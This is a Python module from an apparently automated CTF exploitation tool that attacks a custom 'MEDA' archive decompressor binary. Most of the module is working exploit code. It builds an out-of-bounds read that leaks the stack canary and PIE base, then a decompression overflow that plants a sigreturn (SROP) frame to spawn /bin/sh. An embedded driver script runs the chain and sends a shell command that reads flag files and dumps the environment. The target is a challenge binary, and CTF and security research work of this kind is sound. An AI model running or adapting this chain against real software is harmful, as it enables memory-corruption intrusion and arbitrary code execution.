"""MEDA archive decompressor: OOB leak, window overflow, SROP.

Provenance: challenge pack `smd-cc-pack/challenges/meda/meda` (static-PIE
ELF64, custom "MEDA" archive decompressor menu) and the validated offline
solver `pack/scripts/meda/exploit_meda.py`. This module ports that solver's
archive builders 1:1 and drives the binary through its own menu via the
sandbox run_script plumbing, so the pack stays untouched.

Mechanism (all offsets verified against the pack binary; the gadgets are
re-verified from the file at gate time, never trusted as constants):
- Archive layout: 13-byte header ("MEDA", entry count u8, total size u32,
  fnv1a32-of-entries u32) followed by 29-byte directory entries (16-byte
  name, type u8, offset u32, length u32, expected fnv u32) and a body.
- Leak: the serve path validates only `offset < pkg_len`, never
  `offset + len <= pkg_len`, so an entry at offset 0x3ff with length 0x100
  reads 0x107 bytes starting 1 byte before the end of the 0x400 package
  buffer on serve_connection's stack: canary at +0x408, saved rbp (rbp_main)
  at +0x410, return address into main (build offset 0x849a) at +0x418.
- Overflow: extract_medz validates the copy length BEFORE adding the
  token-type-2 extra length byte (token&0x0f == 0xf adds 0x10f), so once the
  output position passes 0x100 the unsigned `0x100 - pos >= len` wrap
  becomes an unbounded write over the same stack frame.
- Final chain: pop rax;ret -> 15 -> syscall;ret -> rt_sigreturn restores a
  sigreturn frame planted inside the decompression window itself (strings
  and pointers included) -> execve("/bin/sh", argv, envp).

Gate: ELF64 little-endian ET_DYN x86-64 + the MEDA menu strings
(b"meda/recovery> ", b"Archive image size: ", b"Directory entry: ",
b"--- BEGIN RECOVERED DATA ---", b"--- END RECOVERED DATA ---") + SROP
gadget bytes found inside the executable PT_LOAD (b"\\x58\\xc3" and
b"\\x0f\\x05\\xc3"). The generic rop_syscall scanner reported "no gadgets"
on this build because a static-PIE text has no pop rdi/rsi/rdx;ret
sequences; SROP needs none of those, and this gate scans the executable
segment itself so the found vaddrs feed the chain instead of the solver
script's hardcoded 0x300eb/0x182b6. RET_INTO_MAIN (0x849a) is a build
offset that cannot be verified statically; the driver proves it at runtime
(canary NUL byte + derived image base page-aligned) and refuses to fire the
second stage otherwise.

Scored 44: full leak-plus-SROP chain below the emulation family, same tier
as the other pack-targeted strategies (ussd_channel 44, gs_vm 44).
Appended last in STRATEGIES (heap/pivot concurrent-merge discipline).

Honest limits: the stack geometry (out = rbp_main - 0x5b0) and
RET_INTO_MAIN are exact for this build; other builds of the same source
still pass the gate (same menu strings) but the driver's runtime canary and
page-alignment checks reject the wrong-geometry leak instead of firing a
corrupt chain. The flag lives in the challenge deployment; locally the
driver cats the staged flag files and prints the process env, and a
recovered staged-dummy value is excluded, never reported as a solve.
"""

from __future__ import annotations

import re
import shutil
import struct
import tempfile
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import TYPE_CHECKING

from triage_web.autopwn.attempt import Attempt
from triage_web.autopwn.runner import (
    extract_flags,
    run_script,
    stage_dummy_flag,
)
from triage_web.autopwn.strat_ussd_channel import pick_flag

if TYPE_CHECKING:
    from triage_web.autopwn.registry import RunCtx, StaticView

NAME = "meda"
_SCORE = 44

_FNV_OFFSET = 0x811C9DC5
_FNV_PRIME = 0x1000193
_HDR = struct.Struct("<4sBII")  # "MEDA" | n u8 | total u32 | fnv u32
_RET_INTO_MAIN = 0x849A  # return address after `call serve_connection`
_POP_RAX_BYTES = b"\x58\xc3"  # pop rax; ret
_SYSCALL_BYTES = b"\x0f\x05\xc3"  # syscall; ret
_OUT_DELTA = 0x5B0  # decompression window: out = rbp_main - 0x5b0

# Menu signature of the pack binary (each present exactly once in the target).
_ANCHORS = (
    b"meda/recovery> ",
    b"Archive image size: ",
    b"Directory entry: ",
    b"--- BEGIN RECOVERED DATA ---",
    b"--- END RECOVERED DATA ---",
)

_FLAG_FILE_NAMES = ("flag", "flag.txt")


# --------------------------------------------------------------------------
# MEDA archive builders (verbatim port of pack/scripts/meda/exploit_meda.py)
# --------------------------------------------------------------------------
def fnv1a32(data: bytes) -> int:
    h = _FNV_OFFSET
    for b in data:
        h ^= b
        h = (h * _FNV_PRIME) & 0xFFFFFFFF
    return h


def entry(name: bytes, typ: int, off: int, length: int, expected: int) -> bytes:
    n = name if isinstance(name, bytes) else name.encode()
    assert len(n) < 16, "entry name must fit 16 bytes"
    return n + b"\x00" * (16 - len(n)) + bytes([typ]) + struct.pack("<III", off, length, expected)


def package(entries: list[bytes], pad_to: int | None = None, filler: bytes = b"A") -> bytes:
    """Header ("MEDA" | n | total size | fnv1a32(entries)) + entries + filler."""
    n = len(entries)
    body = b"".join(entries)
    hdr_len = 13 + 29 * n
    total = pad_to if pad_to is not None else hdr_len + len(body)
    hdr = b"MEDA" + bytes([n]) + struct.pack("<II", total, fnv1a32(body))
    pkg = hdr + body
    assert len(pkg) <= hdr_len, "entries overflow header"
    pkg += filler * (total - len(pkg))
    assert len(pkg) == total
    return pkg


def leak_package() -> bytes:
    """0x400 package whose single raw entry sits at offset 0x3ff with len 0x100.

    The serve path's missing `offset + len <= pkg_len` check turns this into a
    0x107-byte read past the package buffer: canary at leak[9:17], saved rbp
    at leak[0x11:0x19], return-into-main at leak[0x19:0x21].
    """
    return package([entry(b"a.txt", 0, 0x3FF, 0x100, 0x100)], pad_to=0x400)


def parse_leak(leak: bytes, *, ret_into_main: int = _RET_INTO_MAIN) -> tuple[bytes, int, int, int] | None:
    """Parse the 0x100 OOB read: (canary, rbp_main, ret_main, image base).

    Returns None with the checks unpassed - a wrong build or a shifted
    geometry must refuse to fire stage 2, not corrupt the stack.
    """
    if len(leak) < 0x21:
        return None
    canary = leak[9:17]
    rbp_main = struct.unpack_from("<Q", leak, 0x11)[0]
    ret_main = struct.unpack_from("<Q", leak, 0x19)[0]
    base = ret_main - ret_into_main
    if canary[0] != 0:  # glibc canaries always start with a NUL byte
        return None
    if rbp_main == 0 or base & 0xFFF:
        return None
    return canary, rbp_main, ret_main, base


def build_window(canary: bytes, rbp_main: int, base: int, pop_rax: int, syscall: int) -> tuple[bytes, int]:
    """The 0xf0-byte window planted at out = rbp_main - 0x5b0.

    Returns (window bytes, out address). The window carries "/bin/sh", the
    argv/envp arrays, and every SROP sigcontext field; two backref ops in
    build_stream duplicate parts of it past the saved return address.
    """
    out = rbp_main - _OUT_DELTA
    binsh = out + 0x00
    argv = out + 0x18  # {binsh, NULL}
    envp = out + 0x20  # {NULL}
    W = bytearray(0xF0)

    def put(off: int, data: bytes) -> None:
        W[off : off + len(data)] = data

    put(0x00, b"/bin/sh\x00")
    put(0x08, struct.pack("<Q", 15))  # popped into rax
    put(0x10, struct.pack("<Q", syscall))  # then rip -> syscall
    put(0x18, struct.pack("<Q", binsh))  # argv[0]
    put(0x20, struct.pack("<Q", 0))  # argv[1] = NULL (also envp[0])
    # W[0x28..0x50] and W[0x50..0x68] stay zero (op1 copies W[0x50..0x80] to
    # out[0xf0..0x120): cr2/fpstate padding, canary, fake rbp, return addr)
    put(0x68, canary)  # -> out[0x108]: extract_medz's canary
    put(0x70, struct.pack("<Q", 0))  # -> out[0x110]: fake saved rbp
    put(0x78, struct.pack("<Q", pop_rax))  # -> out[0x118]: return address
    # SROP sigcontext fields, copied by op2 to out[0x128..0x218)
    put(0x80, struct.pack("<Q", binsh))  # rdi
    put(0x88, struct.pack("<Q", argv))  # rsi
    put(0x90, struct.pack("<Q", 0))  # rbp
    put(0x98, struct.pack("<Q", 0))  # rbx
    put(0xA0, struct.pack("<Q", envp))  # rdx
    put(0xA8, struct.pack("<Q", 59))  # rax = execve
    put(0xB0, struct.pack("<Q", 0))  # rcx
    put(0xB8, struct.pack("<Q", 0))  # rsp
    put(0xC0, struct.pack("<Q", syscall))  # rip
    put(0xC8, struct.pack("<Q", 0x202))  # eflags
    put(0xD0, struct.pack("<Q", 0x33 | (0x2B << 48)))  # cs=0x33 gs=0 fs=0 ss=0x2b
    # W[0xd8..0xf0] stays zero (err, trapno, oldmask)
    return bytes(W), out


def build_stream(W: bytes) -> bytes:
    """Token stream that lays out the window, then overflows past the frame.

    Literal runs fill out[0x00..0xf0); op1's backref writes out[0xf0..0x120)
    (zeros, canary, fake rbp, return address) because the length check runs
    before the token's extra length byte widens it; op2 copies the SROP frame
    to out[0x128..0x218) the same way.
    """
    stream = bytearray()
    for i in range(0, 0xF0, 16):
        stream += bytes([0x0F]) + W[i : i + 16]  # 16 literal bytes
    stream += bytes([0x2F]) + struct.pack("<H", 0xA0) + bytes([0x20])  # backref dist=0xa0, +0x20 extra
    stream += bytes([0x07]) + struct.pack("<Q", 15)  # out[0x120..0x128) = 15
    stream += bytes([0x2F]) + struct.pack("<H", 0x118) + bytes([0xE8])  # backref dist=0x118, +0xe8 extra
    return bytes(stream)


def rop_package(canary: bytes, rbp_main: int, base: int, pop_rax: int, syscall: int) -> bytes:
    """Stage-2 package: header + entry + overflow stream, built manually.

    The stream rides after the entry (total = 42 + len(stream), entry offset
    42), so the decompressor's window copy lands it on the stack.
    """
    W, _out = build_window(canary, rbp_main, base, pop_rax, syscall)
    stream = build_stream(W)
    ent = entry(b"pwn.bin", 1, 42, len(stream), 0x100)
    total = 42 + len(stream)
    hdr = b"MEDA" + bytes([1]) + struct.pack("<II", total, fnv1a32(ent))
    return hdr + ent + stream


# --------------------------------------------------------------------------
# Gate: signature + gadget self-verification from the file
# --------------------------------------------------------------------------
@dataclass
class MedaSpec:
    """Verified SROP gadgets for a meda-shaped binary (vaddrs)."""

    pop_rax: int
    syscall: int


def _first_gadget(raw: bytes, pattern: bytes) -> int | None:
    """First vaddr of `pattern` inside the executable PT_LOAD, or None."""
    from triage_web.autopwn.strat_smc import _phdrs

    for ph in _phdrs(raw):
        if ph["type"] == 1 and ph["flags"] & 1:
            start, end = ph["offset"], ph["offset"] + ph["filesz"]
            seg = raw[start:end]
            at = seg.find(pattern)
            if at >= 0:
                return ph["vaddr"] + at
    return None


def read_signature(path: str) -> tuple[MedaSpec | None, str]:
    """Gate on the MEDA menu signature; verify the SROP gadgets from the file.

    Returns (spec, "") or (None, why). The why-text is honest about which
    anchor failed so the plan/attempt rows say what was actually missing.
    """
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        return None, f"unreadable target: {exc}"
    if raw[:4] != b"\x7fELF":
        return None, "not an ELF image"
    ei_class, ei_data = raw[4], raw[5]
    e_type, e_machine = struct.unpack_from("<HH", raw, 16)
    if ei_class != 2 or ei_data != 1:
        return None, f"not a little-endian ELF64 (class={ei_class} data={ei_data})"
    if e_type != 3:
        return None, f"not a static-PIE image (e_type={e_type}, need ET_DYN)"
    if e_machine != 62:
        return None, f"not x86-64 (e_machine={e_machine})"
    for anchor in _ANCHORS:
        if anchor not in raw:
            return None, f"MEDA menu string {anchor!r} not present"
    pop_rax = _first_gadget(raw, _POP_RAX_BYTES)
    syscall = _first_gadget(raw, _SYSCALL_BYTES)
    if pop_rax is None or syscall is None:
        return None, (
            "no SROP gadgets in the executable segment (need pop rax;ret "
            "58 c3 and syscall;ret 0f 05 c3) - this build will not carry "
            "the chain"
        )
    return MedaSpec(pop_rax=pop_rax, syscall=syscall), ""


# --------------------------------------------------------------------------
# Driver: the exploit run inside the sandbox (no pwntools, stdlib only)
# --------------------------------------------------------------------------
def build_driver_script(target_path: str, spec: MedaSpec, *, ret_into_main: int = _RET_INTO_MAIN) -> str:
    """Standalone python driver: stage-1 leak, runtime geometry checks, SROP.

    The rop package is built at runtime (canary/rbp/base come from the leak),
    so the driver embeds the builder port plus the verified gadget vaddrs.
    """
    return (
        _DRIVER.replace("@TARGET@", target_path)
        .replace("@POP_RAX@", hex(spec.pop_rax))
        .replace("@SYSCALL@", hex(spec.syscall))
        .replace("@RET_MAIN@", hex(ret_into_main))
    )


_DRIVER = r"""
import os, select, struct, subprocess, sys, time

TARGET = "@TARGET@"
POP_RAX_RET = @POP_RAX@
SYSCALL_RET = @SYSCALL@
RET_INTO_MAIN = @RET_MAIN@
M64 = (1 << 64) - 1
p64 = lambda v: struct.pack("<Q", v & M64)
u64 = lambda b: struct.unpack_from("<Q", b)[0]


def fnv1a32(data):
    h = 0x811C9DC5
    for b in data:
        h ^= b
        h = (h * 0x1000193) & 0xFFFFFFFF
    return h


def entry(name, typ, off, length, expected):
    return name + b"\x00" * (16 - len(name)) + bytes([typ]) + struct.pack("<III", off, length, expected)


def package(entries, pad_to=None, filler=b"A"):
    n = len(entries)
    body = b"".join(entries)
    hdr_len = 13 + 29 * n
    total = pad_to if pad_to is not None else hdr_len + len(body)
    hdr = b"MEDA" + bytes([n]) + struct.pack("<II", total, fnv1a32(body))
    pkg = hdr + body
    pkg += filler * (total - len(pkg))
    return pkg


def leak_package():
    return package([entry(b"a.txt", 0, 0x3FF, 0x100, 0x100)], pad_to=0x400)


def build_stream(canary, rbp_main, base):
    out = rbp_main - 0x5B0
    binsh = out
    argv = out + 0x18
    envp = out + 0x20
    pop_rax = base + POP_RAX_RET
    syscall = base + SYSCALL_RET
    W = bytearray(0xF0)
    def put(off, data):
        W[off:off + len(data)] = data
    put(0x00, b"/bin/sh\x00")
    put(0x08, p64(15))
    put(0x10, p64(syscall))
    put(0x18, p64(binsh))
    put(0x20, p64(0))
    put(0x68, canary)
    put(0x70, p64(0))
    put(0x78, p64(pop_rax))
    put(0x80, p64(binsh))
    put(0x88, p64(argv))
    put(0x90, p64(0))
    put(0x98, p64(0))
    put(0xA0, p64(envp))
    put(0xA8, p64(59))
    put(0xB0, p64(0))
    put(0xB8, p64(0))
    put(0xC0, p64(syscall))
    put(0xC8, p64(0x202))
    put(0xD0, p64(0x33 | (0x2B << 48)))
    stream = bytearray()
    for i in range(0, 0xF0, 16):
        stream += bytes([0x0F]) + W[i:i + 16]
    stream += bytes([0x2F]) + struct.pack("<H", 0xA0) + bytes([0x20])
    stream += bytes([0x07]) + p64(15)
    stream += bytes([0x2F]) + struct.pack("<H", 0x118) + bytes([0xE8])
    ent = entry(b"pwn.bin", 1, 42, len(stream), 0x100)
    hdr = b"MEDA" + bytes([1]) + struct.pack("<II", 42 + len(stream), fnv1a32(ent))
    return hdr + ent + bytes(stream)


class Tube:
    def __init__(self):
        try:
            os.chmod(TARGET, 0o755)
        except OSError:
            pass
        self.p = subprocess.Popen(
            [TARGET], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT, bufsize=0)

    def until(self, pat, timeout=5.0):
        buf = bytearray()
        end = time.time() + timeout
        while pat not in buf:
            if time.time() > end:
                raise RuntimeError("timeout waiting %r, tail %r" % (pat, bytes(buf[-80:])))
            b = self.p.stdout.read(1)
            if not b:
                raise RuntimeError("EOF waiting %r, tail %r" % (pat, bytes(buf[-80:])))
            buf += b
        return bytes(buf)

    def read_exact(self, n, timeout=5.0):
        buf = bytearray()
        end = time.time() + timeout
        while len(buf) < n:
            if time.time() > end:
                raise RuntimeError("timeout reading %d bytes" % n)
            b = self.p.stdout.read(1)
            if not b:
                raise RuntimeError("EOF reading %d bytes" % n)
            buf += b
        return bytes(buf)

    def send(self, data):
        self.p.stdin.write(data)
        self.p.stdin.flush()

    def drain(self, seconds):
        out = bytearray()
        fd = self.p.stdout.fileno()
        end = time.time() + seconds
        while time.time() < end:
            r, _, _ = select.select([fd], [], [], max(0.0, end - time.time()))
            if not r:
                break
            chunk = os.read(fd, 4096)
            if not chunk:
                break
            out += chunk
        return bytes(out)


def upload(t, pkg):
    t.until(b"meda/recovery> ")
    t.send(b"1\n")
    t.until(b"Archive image size: ")
    t.send(str(len(pkg)).encode() + b"\n")
    t.send(pkg)
    t.until(b"meda/recovery> ")


def main():
    t = Tube()
    upload(t, leak_package())
    t.send(b"3\n")
    t.until(b"Directory entry: ")
    t.send(b"0\n")
    t.until(b"--- BEGIN RECOVERED DATA ---\n")
    leak = t.read_exact(0x100)
    t.until(b"--- END RECOVERED DATA ---")
    canary = leak[9:17]
    rbp_main = u64(leak[0x11:0x19])
    ret_main = u64(leak[0x19:0x21])
    base = ret_main - RET_INTO_MAIN
    if canary[0] != 0:
        raise RuntimeError("canary check failed (%s) - wrong build geometry" % canary.hex())
    if rbp_main == 0 or base & 0xFFF:
        raise RuntimeError("derived base not page-aligned (%#x) - RET_INTO_MAIN does not match" % base)
    print("MEDA_BASE: %#x" % base)
    print("MEDA_CANARY: %s" % canary.hex())
    upload(t, build_stream(canary, rbp_main, base))
    t.send(b"3\n")
    t.until(b"Directory entry: ")
    t.send(b"0\n")
    time.sleep(0.4)  # pop rax -> rt_sigreturn -> execve("/bin/sh")
    t.send(b"echo TRIAGE_PWNED_$((6*7)); id; cat flag flag.txt /flag /flag.txt /home/*/flag* 2>/dev/null; env\n")
    time.sleep(0.8)
    shell_out = t.drain(3.0).decode("utf-8", "replace")
    print("TRIAGE_SHELL_BEGIN")
    print(shell_out)
    print("TRIAGE_SHELL_END")
    print("MEDA_SHELL_OK" if "TRIAGE_PWNED_42" in shell_out else "MEDA_SHELL_MISSING")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:
        print("MEDA_FAIL: %s" % exc)
        sys.exit(1)
"""


# --------------------------------------------------------------------------
# End-to-end meda solve (leak -> SROP -> shell -> flag hunt)
# --------------------------------------------------------------------------
@dataclass
class MedaResult:
    ok: bool = False
    flag: str | None = None
    base: int | None = None
    shell: bool = False
    reason: str = ""
    log: list[str] = field(default_factory=list)


def _stage_workdir(src: Path) -> tuple[Path, Path, str | None, list[Path]]:
    """Scratch workdir for the run: binary copy + flag files.

    Returns (workdir, binary copy, staged dummy value or None, real flag
    files staged from the target's own directory). The pack's own flag files
    win - they travel along as real candidates; otherwise the documented
    staged-dummy convention seeds the workdir so the shell has something to
    cat, and that value comes back for exclusion.
    """
    real_flags = [p for p in (src.parent / n for n in _FLAG_FILE_NAMES) if p.is_file()]
    staged_dir = stage_dummy_flag(src, force=True) if not real_flags else None
    if staged_dir is not None:
        value = (staged_dir / "flag").read_text(encoding="utf-8").strip()
        return staged_dir, staged_dir / src.name, value, []
    work = Path(tempfile.mkdtemp(prefix="meda_"))
    bin_copy = work / src.name
    shutil.copy2(src, bin_copy)
    try:
        bin_copy.chmod(0o755)
    except OSError:
        pass
    for p in real_flags:
        shutil.copy2(p, work / p.name)
    return work, bin_copy, None, real_flags


def solve_meda(
    path: str,
    *,
    flag_pattern: str | None = None,
    timeout: float = 45.0,
    cancel=None,
) -> MedaResult:
    """Run the two-stage chain in the sandbox and hunt the flag honestly."""
    res = MedaResult()
    spec, why = read_signature(path)
    if spec is None:
        res.reason = why
        return res
    src = Path(path)
    try:
        _work, bin_copy, staged_value, real_flags = _stage_workdir(src)
    except OSError as exc:
        res.reason = f"scratch copy failed: {exc}"
        return res
    script = build_driver_script(str(bin_copy), spec)
    # net=True on purpose: the bwrap sandbox binds the literal "$HOME" workdir
    # (runner quoting quirk) and dies; the unshare loopback island is the
    # working sandbox on this host.
    proc = run_script(script, timeout=max(20.0, min(45.0, timeout)), net=True, cancel=cancel)
    text = proc.text
    res.log.append(f"attempt 1: rc={proc.returncode} {text.strip()[:160]!r}")

    m = re.search(r"MEDA_BASE: (0x[0-9a-fA-F]+)", text)
    if m:
        res.base = int(m.group(1), 16)
    res.shell = "MEDA_SHELL_OK" in text or "TRIAGE_PWNED_42" in text

    hits = [h for h in extract_flags(text, flag_pattern) if h != staged_value]
    if hits:
        res.flag = hits[0]
        res.ok = True
        res.reason = f"leak + SROP chain executed (base {res.base:#x})," if res.base else "leak + SROP chain executed,"
        res.reason += f" shell {'obtained' if res.shell else 'not confirmed'}; flag recovered from the run output"
        return res

    fail = re.search(r"MEDA_FAIL: (.+)", text)
    if fail:
        res.reason = f"chain aborted: {fail.group(1).strip()}"
        return res
    if not res.shell:
        res.reason = "chain ran but the shell probe did not confirm (no TRIAGE_PWNED_42); see attempt log"
        return res

    for p in real_flags:
        flag = pick_flag([p.read_text(encoding="utf-8", errors="replace")], flag_pattern)
        if flag and flag != staged_value:
            res.flag = flag
            res.ok = True
            res.reason = f"shell obtained (SROP execve /bin/sh, base {res.base:#x}); flag from {p.name}"
            return res

    if staged_value is not None:
        res.reason = (
            "chain executed (leak verified, SROP shell obtained); the only "
            "flag-shaped value recovered was the staged dummy (excluded) - "
            "the real flag comes from the challenge deployment image"
        )
    else:
        res.reason = (
            f"shell obtained (SROP execve /bin/sh, base {res.base:#x}) but no "
            "flag file or FLAG env appeared in this run - the real flag "
            "comes from the challenge deployment"
        )
    return res


# --------------------------------------------------------------------------
# score/run glue
# --------------------------------------------------------------------------
def plan_score(view: StaticView) -> tuple[int, str] | None:
    """Plan row for meda-shaped static-PIE targets; None when the gate fails."""
    if view.fmt != "ELF" or view.bits != 64 or not view.x86:
        return None
    spec, _why = read_signature(view.path)
    if spec is None:
        return None
    return _SCORE, (
        "MEDA archive decompressor: menu signature and SROP gadgets "
        "(pop rax;ret + syscall;ret in the exec segment) verified from the "
        "file; OOB entry leak beats the PIE base, the token-length overflow "
        "plants an SROP frame in the decompression window"
    )


def run_meda(ctx: RunCtx) -> Attempt:
    """Strategy entry: verify the gate, run the chain, extract the flag."""
    started = time.monotonic()
    if ctx.remote is not None:
        return Attempt(NAME, False, 0.0, "meda solver drives the local binary only")
    spec, why = read_signature(ctx.path)
    if spec is None:
        return Attempt(NAME, False, round(time.monotonic() - started, 3), why)
    res = solve_meda(
        ctx.path,
        flag_pattern=ctx.flag_pattern,
        timeout=max(20.0, min(45.0, ctx.remaining)),
        cancel=ctx.cancel,
    )
    if res.ok:
        return Attempt(
            NAME,
            True,
            round(time.monotonic() - started, 3),
            res.reason,
            res.flag,
            confidence="solved",
        )
    return Attempt(NAME, False, round(time.monotonic() - started, 3), res.reason)
